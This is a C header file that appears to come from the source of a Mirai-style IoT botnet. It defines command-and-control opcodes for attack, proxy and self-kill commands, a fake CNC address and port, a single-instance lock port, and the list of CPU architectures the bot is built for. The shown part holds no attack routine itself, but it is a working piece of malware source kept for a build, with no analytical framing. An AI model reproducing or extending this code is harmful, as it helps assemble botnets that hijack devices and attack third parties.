#pragma once

#include <unistd.h>
#include <stdint.h>
#include <stdarg.h>

#define STDIN   0
#define STDOUT  1
#define STDERR  2

#define FALSE   0
#define TRUE    1
typedef char BOOL;

typedef uint32_t ipv4_t;
typedef uint16_t port_t;

static int enable = 1;

#define INET_ADDR(o1,o2,o3,o4) (htonl((o1 << 24) | (o2 << 16) | (o3 << 8) | (o4 << 0)))
#define NONBLOCK(fd) (fcntl(fd, F_SETFL, O_NONBLOCK | fcntl(fd, F_GETFL, 0)))
#define REUSE_ADDR(fd) (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &enable, sizeof(int)));
#define REUSE_PORT(fd) (setsockopt(fd, SOL_SOCKET, SO_REUSEPORT, &enable, sizeof(int)));

#define SINGLE_INSTANCE_PORT 4454
#define MAX_CNC_TRIES 1000

#define LOCALHOST (INET_ADDR(127,0,0,1))

#define FAKE_CNC_ADDR   INET_ADDR(1,2,3,4)
#define FAKE_CNC_PORT   47518

#define CNC_OP_PING         0x00
#define CNC_OP_KILLSELF     0x10
#define CNC_OP_KILLATTKS    0x20
#define CNC_OP_PROXY        0x30
#define CNC_OP_ATTACK       0x40

/* Global symbols fixed for v10.2 multifile build */
extern uint8_t GET_UID;
extern int lockdown;
extern ipv4_t LOCAL_ADDR;
extern struct resolv_entries *entries;
extern char id_buf[32];

/* Redundant standard declarations removed for build stability */
// int sprintf(char *str, const char *format, ...);
// void *memset(void *s, int c, size_t n);
// char *strstr(const char *haystack, const char *needle);
// char *strtok(char *str, const char *delim);
// int remove(const char *pathname);
// int system(const char *command);
// char *itoa(int value, char *str, int base);
// int strcmp(const char *s1, const char *s2);
// void *calloc(size_t nmemb, size_t size);

static char *arch_names[] = { "arm", "arm7", "mips", "mipsel", "x86_64", "sh4", "ppc", "m68k"};

#ifdef DEBUG
static char *outptr;
static void xputc(char c)
{
	if (outptr) {
		*outptr++ = c;
	} else {
		write(STDOUT, &c, 1);
	}
}

static void xputs(const char *s)
{
	while (*s)
		xputc(*s++);
}
#endif
